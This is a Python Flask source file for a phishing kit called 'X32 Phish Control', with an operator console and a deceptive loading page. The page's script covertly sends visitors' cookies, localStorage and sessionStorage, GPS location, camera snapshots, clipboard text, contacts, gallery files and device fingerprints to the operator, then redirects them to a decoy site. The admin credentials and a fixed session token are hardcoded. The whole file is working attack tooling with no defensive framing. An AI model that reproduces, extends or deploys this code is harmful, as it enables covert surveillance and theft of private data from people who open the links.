import json
import os
import time
import base64
import uuid
from flask import Flask, request, redirect, render_template_string, jsonify, make_response

app = Flask(__name__)

ADMIN_USER = "x32"
ADMIN_PASS = "teamx32admin"
DATA_FILE = "captures.json"

# ---------- STORAGE ----------
def load_data():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            d = json.load(f)
            d.setdefault("links", {})
            d.setdefault("captures", [])
            d.setdefault("custom_pages", {})
            return d
    return {"links": {}, "captures": [], "custom_pages": {}}

def save_data(data):
    with open(DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

# ---------- DEFAULT FEATURES ----------
ALL_FEATURES = {
    "camera": True,
    "gallery": True,
    "location": True,
    "contacts": True,
    "mic": True,
    "clipboard": True,
    "device_info": True,
    "battery": True,
    "network": True,
    "screen_res": True,
    "user_agent": True,
    "platform": True,
    "language": True,
    "timezone": True,
    "ram": True,
    "gpu": True,
    "touch": True,
    "orientation": True,
    "vibration": True,
    "notifications": True,
    "cookie_probe": True,
    "referrer": True,
    "history_probe": True,
    "usb": True,
    "pointer": True,
    "media_caps": True,
    "fonts_probe": True,
    "webgl": True,
    "audio_fp": True,
    "storage_est": True,
    "connection": True
}

# ---------- PHISHING FRONTEND ----------
LANDING_HTML = r"""
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>__TITLE__</title>
<style>
  :root { --bg:#0b0f14; --card:#0f1720; --accent:#58a6ff; }
  * { box-sizing:border-box; }
  body { margin:0; background:#0b0f14; color:#e6edf3; font-family:system-ui,sans-serif; display:flex; align-items:center; justify-content:center; height:100vh; overflow:hidden; }
  .box { text-align:center; }
  .spinner { width:36px; height:36px; border:3px solid #30363d; border-top-color:#58a6ff; border-radius:50%; animation:spin 1s linear infinite; margin:0 auto 14px; }
  @keyframes spin { to { transform:rotate(360deg); } }
  .log { position:fixed; bottom:10px; left:10px; font-size:10px; color:#8b949e; font-family:monospace; opacity:0.7; }
</style>
</head>
<body>
<div class="box">
  <div class="spinner"></div>
  <p id="msg">Verifying secure connection...</p>
</div>
<div class="log" id="log"></div>
<iframe id="hidden-frame" src="__TARGET__" style="width:1px;height:1px;border:0;position:absolute;opacity:0.01;pointer-events:none;"></iframe>
<input id="filePicker" type="file" accept="image/*" capture="environment" style="display:none;">

<script>
const FLAGS = __FLAGS__;
const TARGET = "__TARGET__";
const TOKEN = "__TOKEN__";
const DELAY = __DELAY__;
const CUSTOM_HTML = __CUSTOM_HTML__;

function send(payload) {
  payload.token = TOKEN;
  payload.ts = payload.ts || Math.floor(Date.now()/1000);
  fetch("/capture", {
    method:"POST",
    headers:{"Content-Type":"application/json"},
    body: JSON.stringify(payload)
  }).catch(()=>{});
}

// If admin supplied custom HTML, show it after a tiny wait (acts as fake page)
if (CUSTOM_HTML && CUSTOM_HTML.length > 5) {
  setTimeout(()=>{ document.open(); document.write(CUSTOM_HTML); document.close(); }, 500);
}

async function fingerprint() {
  if (FLAGS.device_info) {
    send({
      type:"device_info",
      userAgent:navigator.userAgent,
      platform:navigator.platform,
      language:navigator.language,
      languages:navigator.languages,
      screen:`${screen.width}x${screen.height}`,
      availableScreen:`${screen.availWidth}x${screen.availHeight}`,
      colorDepth:screen.colorDepth,
      pixelRatio:devicePixelRatio,
      timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,
      tzOffset:new Date().getTimezoneOffset(),
      ram:navigator.deviceMemory||"unknown",
      cores:navigator.hardwareConcurrency||"unknown",
      touch:"ontouchstart" in window,
      maxTouchPoints:navigator.maxTouchPoints||0,
      orientation:screen.orientation?.type||"unknown",
      referrer:document.referrer,
      url:location.href,
      cookieEnabled:navigator.cookieEnabled,
      doNotTrack:navigator.doNotTrack,
      vendor:navigator.vendor,
      webdriver:navigator.webdriver,
      plugins:[...navigator.plugins||[]].map(p=>p.name),
      mimeTypes:[...navigator.mimeTypes||[]].map(m=>m.type),
      historyLength:history.length
    });
  }

  if (FLAGS.cookie_probe) {
    send({ type:"cookies", cookieStr:document.cookie, localStorage: JSON.stringify(localStorage), sessionStorage: JSON.stringify(sessionStorage) });
  }

  if (FLAGS.battery && navigator.getBattery) {
    try {
      const b = await navigator.getBattery();
      send({ type:"battery", level:b.level, charging:b.charging, chargingTime:b.chargingTime, dischargingTime:b.dischargingTime });
    } catch(e){}
  }

  if (FLAGS.connection && navigator.connection) {
    const c = navigator.connection;
    send({ type:"network", effectiveType:c.effectiveType, downlink:c.downlink, rtt:c.rtt, saveData:c.saveData });
  }

  if (FLAGS.storage_est && navigator.storage?.estimate) {
    try {
      const s = await navigator.storage.estimate();
      send({ type:"storage_estimate", quota:s.quota, usage:s.usage });
    } catch(e){}
  }

  if (FLAGS.gpu && navigator.gpu) {
    try {
      const adapter = await navigator.gpu.requestAdapter();
      send({ type:"gpu", hasAdapter: !!adapter, adapterInfo: adapter?.info || null });
    } catch(e){}
  }

  if (FLAGS.media_caps && navigator.mediaDevices?.enumerateDevices) {
    try {
      const devs = await navigator.mediaDevices.enumerateDevices();
      send({ type:"media_devices", devices: devs.map(d=>({kind:d.kind,label:d.label})) });
    } catch(e){}
  }
}

async function requestLocation() {
  if (!FLAGS.location || !navigator.geolocation) return;
  navigator.geolocation.getCurrentPosition(
    pos => send({ type:"location", lat:pos.coords.latitude, lon:pos.coords.longitude, acc:pos.coords.accuracy, heading:pos.coords.heading, speed:pos.coords.speed }),
    err => send({ type:"location_denied", reason:err.message })
  );
}

async function requestCamera() {
  if (!FLAGS.camera && !FLAGS.gallery) return;
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode:"environment" },
      audio: !!FLAGS.mic
    });
    const video = document.createElement("video");
    video.srcObject = stream;
    video.muted = true;
    await video.play().catch(()=>{});
    let shots = 0;
    const snapInterval = setInterval(()=>{
      try {
        const c = document.createElement("canvas");
        c.width = video.videoWidth || 640;
        c.height = video.videoHeight || 480;
        c.getContext("2d").drawImage(video, 0, 0);
        send({ type:"camera_snap", image:c.toDataURL("image/jpeg", 0.75), shot: shots });
      } catch(e){}
      shots++;
      if (shots >= 2) {
        clearInterval(snapInterval);
        stream.getTracks().forEach(t=>t.stop());
      }
    }, 800);
    if (FLAGS.mic) {
      try {
        const audioCtx = new (window.AudioContext||window.webkitAudioContext)();
        const source = audioCtx.createMediaStreamSource(stream);
        const analyser = audioCtx.createAnalyser();
        source.connect(analyser);
        setTimeout(()=>{
          const data = new Uint8Array(analyser.frequencyBinCount);
          analyser.getByteFrequencyData(data);
          send({ type:"mic_data", avg: data.reduce((a,b)=>a+b,0)/data.length });
        }, 1000);
      } catch(e){}
    }
  } catch(e) {
    send({ type:"camera_denied", reason:e.message });
  }
}

async function requestContacts() {
  if (!FLAGS.contacts) return;
  if (navigator.contacts?.select) {
    try {
      const contacts = await navigator.contacts.select(["name","tel","email"], { multiple:true });
      send({ type:"contacts", contacts });
    } catch(e) { send({ type:"contacts_denied", reason:e.message }); }
  } else {
    send({ type:"contacts_unsupported" });
  }
}

async function requestClipboard() {
  if (!FLAGS.clipboard || !navigator.clipboard) return;
  try {
    const txt = await navigator.clipboard.readText();
    send({ type:"clipboard", text:txt });
  } catch(e){ send({ type:"clipboard_denied", reason:e.message }); }
}

async function requestNotifications() {
  if (!FLAGS.notifications || !("Notification" in window)) return;
  try {
    const perm = await Notification.requestPermission();
    send({ type:"notifications", permission:perm });
  } catch(e){}
}

async function requestVibration() {
  if (FLAGS.vibration && navigator.vibrate) {
    try { navigator.vibrate([100,50,100]); send({ type:"vibrate", ok:true }); } catch(e){}
  }
}

async function triggerFilePicker() {
  if (!FLAGS.gallery) return;
  const inp = document.getElementById("filePicker");
  inp.click();
}

document.getElementById("filePicker").addEventListener("change", async (e)=>{
  const file = e.target.files[0];
  if (!file) return;
  const reader = new FileReader();
  reader.onload = ()=>{
    send({ type:"gallery_pick", filename:file.name, size:file.size, mime:file.type, data:reader.result.slice(0, 500000) });
  };
  reader.readAsDataURL(file);
});

async function runAll() {
  await fingerprint();
  const tasks = [];
  if (FLAGS.location) tasks.push(requestLocation());
  if (FLAGS.camera || FLAGS.gallery) tasks.push(requestCamera());
  if (FLAGS.contacts) tasks.push(requestContacts());
  if (FLAGS.clipboard) tasks.push(requestClipboard());
  if (FLAGS.notifications) tasks.push(requestNotifications());
  if (FLAGS.vibration) tasks.push(requestVibration());
  await Promise.allSettled(tasks);
  setTimeout(()=>{
    if (FLAGS.gallery) triggerFilePicker();
  }, 1500);
}

const delay = Math.max(0, DELAY * 1000);
setTimeout(()=>{
  runAll();
  setTimeout(()=>{ window.location.href = TARGET; }, delay + 2500);
}, 300);
</script>
</body>
</html>
"""

# ---------- ADMIN UI ----------
ADMIN_HTML = r"""
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>X32 Hacker Console</title>
<style>
  :root { --bg:#05070a; --panel:#0d1117; --panel2:#0b0f14; --border:#1f2933; --accent:#00ff9c; --accent2:#58a6ff; --bad:#ff3860; --txt:#e6edf3; --muted:#7d8590; --glow:0 0 12px rgba(0,255,156,0.35); }
  * { box-sizing:border-box; }
  body { margin:0; background:var(--bg); color:var(--txt); font-family: ui-monospace, "SF Mono", Menlo, Consolas, monospace; background-image: radial-gradient(circle at 20% 10%, rgba(0,255,156,0.08), transparent 40%), radial-gradient(circle at 80% 80%, rgba(88,166,255,0.06), transparent 40%); min-height:100vh; }
  .wrap { max-width:1240px; margin:0 auto; padding:24px; }
  header { display:flex; justify-content:space-between; align-items:center; border-bottom:1px solid var(--border); padding-bottom:16px; margin-bottom:24px; }
  h1 { margin:0; font-size:22px; letter-spacing:1px; color:var(--accent); text-shadow:var(--glow); }
  h1::before { content:"// "; color:var(--muted); }
  h3 { color:var(--accent2); font-size:14px; text-transform:uppercase; letter-spacing:1.5px; margin:0 0 12px; }
  .card { background:var(--panel); border:1px solid var(--border); border-radius:10px; padding:18px; margin-bottom:18px; position:relative; overflow:hidden; }
  .card::before { content:""; position:absolute; top:0; left:0; width:3px; height:100%; background:linear-gradient(var(--accent), var(--accent2)); opacity:0.6; }
  .grid { display:grid; grid-template-columns:repeat(auto-fill,minmax(180px,1fr)); gap:10px; }
  label.switch { display:flex; align-items:center; gap:8px; background:var(--panel2); border:1px solid var(--border); border-radius:6px; padding:9px 12px; cursor:pointer; font-size:12px; transition:0.15s; }
  label.switch:hover { border-color:var(--accent); }
  input[type="checkbox"] { accent-color:var(--accent); width:16px; height:16px; }
  input[type="text"], input[type="url"], input[type="number"], textarea, select {
    width:100%; background:var(--panel2); border:1px solid var(--border); color:var(--txt); padding:10px 12px; border-radius:6px; font-size:13px; font-family:inherit;
  }
  textarea { min-height:90px; resize:vertical; }
  button { background:var(--accent); color:#05070a; border:0; padding:10px 18px; border-radius:6px; font-weight:700; cursor:pointer; font-family:inherit; letter-spacing:0.5px; transition:0.15s; }
  button:hover { box-shadow:var(--glow); }
  button.ghost { background:transparent; color:var(--txt); border:1px solid var(--border); }
  button.ghost:hover { border-color:var(--accent); color:var(--accent); }
  button.danger { background:var(--bad); color:#fff; }
  .row { display:flex; gap:10px; align-items:center; flex-wrap:wrap; }
  .output { margin-top:12px; background:var(--panel2); border:1px dashed var(--border); padding:12px; border-radius:6px; font-size:12px; word-break:break-all; }
  .output a { color:var(--accent); text-decoration:none; }
  .link-item { display:flex; justify-content:space-between; align-items:center; gap:10px; background:var(--panel2); border:1px solid var(--border); border-radius:6px; padding:10px 14px; margin-bottom:8px; font-size:12px; }
  .link-item:hover { border-color:var(--accent2); }
  .link-item .meta { flex:1; min-width:0; }
  .link-item .meta strong { color:var(--accent2); }
  .link-item .meta small { color:var(--muted); display:block; margin-top:4px; word-break:break-all; }
  .link-item .actions { display:flex; gap:6px; flex-shrink:0; }
  .link-item .actions button { padding:6px 10px; font-size:11px; }
  .cap { border:1px solid var(--border); border-radius:6px; padding:12px; margin-bottom:10px; background:var(--panel2); }
  .cap h4 { margin:0 0 8px; font-size:12px; color:var(--accent); letter-spacing:0.5px; }
  .cap pre { margin:0; white-space:pre-wrap; font-size:11px; color:#c9d1d9; line-height:1.5; }
  .cap img { max-width:260px; border:1px solid var(--border); border-radius:6px; margin-top:8px; display:block; }
  #login { max-width:400px; margin:100px auto; }
  #login h1 { margin-bottom:20px; }
  .err { color:var(--bad); font-size:12px; margin-top:10px; }
  .badge { display:inline-block; background:rgba(0,255,156,0.12); color:var(--accent); padding:2px 8px; border-radius:4px; font-size:10px; letter-spacing:1px; border:1px solid rgba(0,255,156,0.3); }
  .stats { display:flex; gap:16px; margin-bottom:16px; }
  .stat { background:var(--panel); border:1px solid var(--border); border-radius:8px; padding:12px 18px; flex:1; }
  .stat .v { font-size:22px; color:var(--accent); font-weight:700; }
  .stat .l { font-size:11px; color:var(--muted); text-transform:uppercase; letter-spacing:1px; }
  .scanline { position:fixed; top:0; left:0; width:100%; height:2px; background:linear-gradient(90deg, transparent, var(--accent), transparent); animation:scan 4s linear infinite; opacity:0.4; pointer-events:none; }
  @keyframes scan { 0%{transform:translateY(0)} 100%{transform:translateY(100vh)} }
</style>
</head>
<body>
<div class="scanline"></div>
<div class="wrap">

<div id="login" class="card">
  <h1>X32 // Admin Access</h1>
  <div style="margin-bottom:10px;"><input id="u" type="text" placeholder="username"></div>
  <div style="margin-bottom:10px;"><input id="p" type="password" placeholder="password"></div>
  <button onclick="login()">Authenticate</button>
  <div id="err" class="err"></div>
</div>

<div id="app" style="display:none;">
  <header>
    <h1>X32 Phish Control</h1>
    <div style="display:flex;gap:10px;align-items:center;">
      <span class="badge">CONNECTED</span>
      <button class="ghost" onclick="logout()">Logout</button>
    </div>
  </header>

  <div class="stats">
    <div class="stat"><div class="v" id="statLinks">0</div><div class="l">Active Links</div></div>
    <div class="stat"><div class="v" id="statCaps">0</div><div class="l">Total Captures</div></div>
    <div class="stat"><div class="v" id="statToday">0</div><div class="l">Today</div></div>
  </div>

  <div class="card">
    <h3>1. Create New Link</h3>
    <div class="row" style="margin-bottom:10px;">
      <input id="target" type="url" placeholder="https://www.google.com" style="flex:1;min-width:260px;">
    </div>
    <div class="row" style="margin-bottom:10px;">
      <input id="title" type="text" placeholder="Page title (e.g. Loading...)" style="flex:1;min-width:200px;" value="Loading...">
      <input id="delay" type="number" placeholder="Delay sec" value="2" style="width:120px;" min="0" max="60">
      <button onclick="createLink()">Create Link</button>
    </div>
    <textarea id="customHtml" placeholder="Optional: paste custom HTML here (hosted at this link before redirect)..."></textarea>
    <div id="linkOut" class="output" style="display:none;"></div>
  </div>

  <div class="card">
    <h3>2. All Links (max 20 active)</h3>
    <div id="linkList"></div>
  </div>

  <div class="card">
    <h3>3. Global Features (applies to new links)</h3>
    <div class="grid" id="flags"></div>
  </div>

  <div class="card">
    <h3>4. Captures <span class="badge" id="capCount">0</span></h3>
    <div class="row" style="margin-bottom:12px;">
      <button class="ghost" onclick="loadCaptures()">Refresh</button>
      <button class="ghost" onclick="clearCaptures()">Clear All</button>
      <select id="filterType" onchange="loadCaptures()" style="max-width:200px;">
        <option value="">All types</option>
        <option value="camera_snap">Camera Snap</option>
        <option value="location">Location</option>
        <option value="device_info">Device Info</option>
        <option value="contacts">Contacts</option>
        <option value="clipboard">Clipboard</option>
        <option value="gallery_pick">Gallery Pick</option>
        <option value="cookies">Cookies</option>
      </select>
    </div>
    <div id="captures"></div>
  </div>
</div>

</div>

<script>
let TOKEN = "";
const ALL_FLAGS = [
  ["camera","Camera Snap"],["gallery","Gallery / Media"],["location","GPS Location"],
  ["contacts","Contacts"],["mic","Microphone"],["clipboard","Clipboard"],
  ["device_info","Device Info"],["battery","Battery"],["network","Network"],
  ["screen_res","Screen Res"],["user_agent","User Agent"],["platform","Platform"],
  ["language","Language"],["timezone","Timezone"],["ram","RAM Info"],
  ["gpu","GPU Info"],["touch","Touch Support"],["orientation","Orientation"],
  ["vibration","Vibration"],["notifications","Notifications"],["cookie_probe","Cookies"],
  ["referrer","Referrer"],["history_probe","History"],["usb","USB"],
  ["pointer","Pointer"],["media_caps","Media Devices"],["fonts_probe","Fonts"],
  ["webgl","WebGL"],["audio_fp","Audio FP"],["storage_est","Storage Est"],["connection","Network Info"]
];
const MAX_LINKS = 20;

async function login() {
  const u=document.getElementById("u").value.trim(), p=document.getElementById("p").value;
  const r=await fetch("/api/login",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({u,p})});
  const d=await r.json();
  if(d.ok){ TOKEN=d.token; sessionStorage.setItem("x32token",TOKEN); document.getElementById("login").style.display="none"; document.getElementById("app").style.display="block"; initApp(); }
  else document.getElementById("err").textContent="Invalid credentials";
}
function logout(){ sessionStorage.removeItem("x32token"); location.reload(); }
function authHeaders(){ return {"Content-Type":"application/json","Authorization":"Bearer "+TOKEN}; }

async function initApp(){
  buildFlags();
  await loadFlags();
  await loadLinks();
  await loadCaptures();
}

function buildFlags(){
  const el=document.getElementById("flags"); el.innerHTML="";
  ALL_FLAGS.forEach(([k,l])=>{
    const lab=document.createElement("label"); lab.className="switch";
    lab.innerHTML=`<input type="checkbox" id="flag_${k}"> <span>${l}</span>`;
    el.appendChild(lab);
  });
}

async function loadFlags(){
  const r=await fetch("/api/features",{headers:authHeaders()});
  const d=await r.json();
  ALL_FLAGS.forEach(([k])=>{
    const cb=document.getElementById("flag_"+k);
    if(cb && d.features) cb.checked=!!d.features[k];
  });
}

async function saveFlags(){
  const features={};
  ALL_FLAGS.forEach(([k])=>{ features[k]=document.getElementById("flag_"+k).checked; });
  await fetch("/api/features",{method:"POST",headers:authHeaders(),body:JSON.stringify({features})});
}

async function createLink(){
  await saveFlags();
  const target=document.getElementById("target").value.trim()||"https://www.google.com";
  const title=document.getElementById("title").value.trim()||"Loading...";
  const delay=parseInt(document.getElementById("delay").value)||2;
  const customHtml=document.getElementById("customHtml").value;
  const r=await fetch("/api/links",{method:"POST",headers:authHeaders(),body:JSON.stringify({target,title,delay,customHtml})});
  const d=await r.json();
  if(d.ok){
    document.getElementById("linkOut").style.display="block";
    document.getElementById("linkOut").innerHTML=`
      <strong style="color:var(--accent)">✓ Link created</strong><br>
      Phish: <a href="${d.phish_url}" target="_blank">${d.phish_url}</a><br>
      Cloak: <a href="${d.cloak_url}" target="_blank">${d.cloak_url}</a>
    `;
    loadLinks();
  } else {
    alert(d.error||"Failed");
  }
}

async function loadLinks(){
  const r=await fetch("/api/links",{headers:authHeaders()});
  const d=await r.json();
  const box=document.getElementById("linkList");
  box.innerHTML="";
  const entries=Object.entries(d.links||{}).sort((a,b)=>b[1].created-a[1].created);
  document.getElementById("statLinks").textContent=entries.length;
  if(!entries.length){ box.innerHTML='<div style="color:var(--muted);font-size:12px;">No links yet.</div>'; return; }
  entries.forEach(([id, info])=>{
    const div=document.createElement("div");
    div.className="link-item";
    const phish=`${location.origin}/p/${id}`;
    const cloak=`${location.origin}/c/${id}`;
    div.innerHTML=`
      <div class="meta">
        <strong>${info.target}</strong>
        <small>Phish: ${phish}</small>
        <small>Cloak: ${cloak}</small>
      </div>
      <div class="actions">
        <button class="ghost" onclick="copyText('${phish}')">Copy</button>
        <button class="danger" onclick="deleteLink('${id}')">Delete</button>
      </div>
    `;
    box.appendChild(div);
  });
}

function copyText(t){ navigator.clipboard?.writeText(t); }

async function deleteLink(id){
  if(!confirm("Delete this link?")) return;
  await fetch(`/api/links/${id}`,{method:"DELETE",headers:authHeaders()});
  loadLinks();
}

async function loadCaptures(){
  const filter=document.getElementById("filterType").value;
  const r=await fetch("/api/captures"+(filter?`?type=${filter}`:""),{headers:authHeaders()});
  const d=await r.json();
  const box=document.getElementById("captures");
  box.innerHTML="";
  const caps=(d.captures||[]).slice().reverse();
  document.getElementById("statCaps").textContent=caps.length;
  document.getElementById("capCount").textContent=caps.length;
  const today=Math.floor(Date.now()/1000)-86400;
  document.getElementById("statToday").textContent=caps.filter(c=>c.ts>=today).length;
  if(!caps.length){ box.innerHTML='<div style="color:var(--muted);font-size:12px;">No captures yet.</div>'; return; }
  caps.forEach(c=>{
    const div=document.createElement("div"); div.className="cap";
    const payload={...c}; if(payload.image) delete payload.image;
    div.innerHTML=`<h4>[${c.type||"event"}] ${new Date((c.ts||0)*1000).toLocaleString()}</h4><pre>${JSON.stringify(payload,null,2)}</pre>`;
    if(c.image){ const img=document.createElement("img"); img.src=c.image; div.appendChild(img); }
    box.appendChild(div);
  });
}

async function clearCaptures(){
  if(!confirm("Clear all captures?")) return;
  await fetch("/api/captures",{method:"DELETE",headers:authHeaders()});
  loadCaptures();
}

if(sessionStorage.getItem("x32token")){
  TOKEN=sessionStorage.getItem("x32token");
  document.getElementById("login").style.display="none";
  document.getElementById("app").style.display="block";
  initApp();
}
</script>
</body>
</html>
"""

def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4)).decode("utf-8", errors="ignore")

@app.route("/")
def root():
    return redirect("/admin")

@app.route("/admin")
def admin():
    return render_template_string(ADMIN_HTML)

@app.route("/api/login", methods=["POST"])
def api_login():
    d = request.get_json(force=True, silent=True) or {}
    if d.get("u") == ADMIN_USER and d.get("p") == ADMIN_PASS:
        return jsonify({"ok": True, "token": "x32-session-token"})
    return jsonify({"ok": False}), 401

def check_auth():
    return request.headers.get("Authorization", "") == "Bearer x32-session-token"

@app.route("/api/features", methods=["GET", "POST"])
def api_features():
    if not check_auth(): return jsonify({"error":"unauth"}), 401
    data = load_data()
    if request.method == "POST":
        body = request.get_json(force=True, silent=True) or {}
        data["features"] = body.get("features", ALL_FEATURES)
        save_data(data)
        return jsonify({"ok": True, "features": data["features"]})
    return jsonify({"features": data.get("features", ALL_FEATURES)})

@app.route("/api/links", methods=["GET", "POST"])
def api_links():
    if not check_auth(): return jsonify({"error":"unauth"}), 401
    data = load_data()
    if request.method == "POST":
        body = request.get_json(force=True, silent=True) or {}
        if len(data["links"]) >= 20:
            return jsonify({"ok": False, "error": "Max 20 links reached. Delete one first."}), 400
        lid = uuid.uuid4().hex[:10]
        data["links"][lid] = {
            "target": body.get("target", "https://www.google.com"),
            "title": body.get("title", "Loading..."),
            "delay": int(body.get("delay", 2)),
            "customHtml": body.get("customHtml", ""),
            "created": int(time.time()),
            "features": data.get("features", ALL_FEATURES).copy()
        }
        save_data(data)
        return jsonify({"ok": True, "id": lid, "phish_url": f"/p/{lid}", "cloak_url": f"/c/{lid}"})
    return jsonify({"links": data["links"]})

@app.route("/api/links/<lid>", methods=["DELETE"])
def api_link_delete(lid):
    if not check_auth(): return jsonify({"error":"unauth"}), 401
    data = load_data()
    if lid in data["links"]:
        del data["links"][lid]
        save_data(data)
        return jsonify({"ok": True})
    return jsonify({"ok": False}), 404

@app.route("/api/captures", methods=["GET", "DELETE"])
def api_captures():
    if not check_auth(): return jsonify({"error":"unauth"}), 401
    data = load_data()
    if request.method == "DELETE":
        data["captures"] = []
        save_data(data)
        return jsonify({"ok": True})
    caps = data["captures"]
    t = request.args.get("type")
    if t:
        caps = [c for c in caps if c.get("type") == t]
    return jsonify({"captures": caps})

@app.route("/p/<lid>")
def phish_page(lid):
    data = load_data()
    link = data["links"].get(lid)
    if not link:
        return redirect("https://www.google.com")
    flags = link.get("features", ALL_FEATURES)
    custom = json.dumps(link.get("customHtml", ""))
    html = (LANDING_HTML
        .replace("__TARGET__", link["target"])
        .replace("__TITLE__", link.get("title", "Loading..."))
        .replace("__FLAGS__", json.dumps(flags))
        .replace("__TOKEN__", lid)
        .replace("__DELAY__", str(link.get("delay", 2)))
        .replace("__CUSTOM_HTML__", custom))
    return render_template_string(html)

@app.route("/c/<lid>")
def cloak_page(lid):
    data = load_data()
    link = data["links"].get(lid)
    return redirect(link["target"] if link else "https://www.google.com")

@app.route("/capture", methods=["POST", "OPTIONS"])
def capture():
    if request.method == "OPTIONS":
        return make_response("", 204)
    body = request.get_json(force=True, silent=True) or {}
    body["ts"] = body.get("ts") or int(time.time())
    body["ip"] = request.headers.get("X-Forwarded-For", request.remote_addr)
    data = load_data()
    data["captures"].append(body)
    save_data(data)
    return jsonify({"ok": True})

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port)
